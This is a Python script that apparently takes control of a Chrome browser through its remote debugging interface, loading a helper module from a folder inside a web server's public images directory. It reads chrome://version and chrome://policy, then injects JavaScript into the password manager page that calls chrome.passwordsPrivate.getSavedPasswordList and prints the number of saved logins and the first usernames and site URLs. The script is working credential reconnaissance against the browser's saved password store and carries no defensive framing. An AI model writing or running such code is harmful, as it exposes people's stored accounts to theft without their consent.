import sys, os, json, time
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
sys.path.insert(0, BASE)
import run

def get_page(url, js=None, wait=2.5):
    t = run.new_target('about:blank')
    ws = run.WS(t['webSocketDebuggerUrl'])
    out = {'url': url}
    try:
        try: ws.call('Page.enable', timeout=8)
        except Exception: pass
        try: ws.call('Runtime.enable', timeout=8)
        except Exception: pass
        ws.call('Page.navigate', {'url': url}, timeout=20)
        time.sleep(wait)
        if js:
            r = ws.call('Runtime.evaluate', {'expression': js, 'returnByValue': True, 'awaitPromise': True}, timeout=25)
            out['js'] = run.js_val(r)
        r2 = ws.call('Runtime.evaluate', {'expression': 'document.body?document.body.innerText.slice(0,1500):""', 'returnByValue': True}, timeout=10)
        out['text'] = run.js_val(r2)
    finally:
        try: ws.s.close()
        except Exception: pass
        run.close_target(t.get('id',''))
    return out

JS_LIST = r"""(()=>new Promise((resolve)=>{
  const out={};
  const fin=()=>resolve(JSON.stringify(out));
  try{chrome.passwordsPrivate.getSavedPasswordList((l)=>{out.n=(l||[]).length;out.s0=(l||[]).slice(0,3).map(x=>({u:x.username,url:x.url}));fin();});}
  catch(e){out.err='list '+e;fin();}
  setTimeout(()=>{out.timeout=true;fin();},7000);
}))()"""

res = {}
res['version'] = get_page('chrome://version')
res['policy'] = get_page('chrome://policy')
res['pwmgr'] = get_page('chrome://password-manager/passwords', JS_LIST, wait=3.5)
print(json.dumps(res, ensure_ascii=False)[:8000])
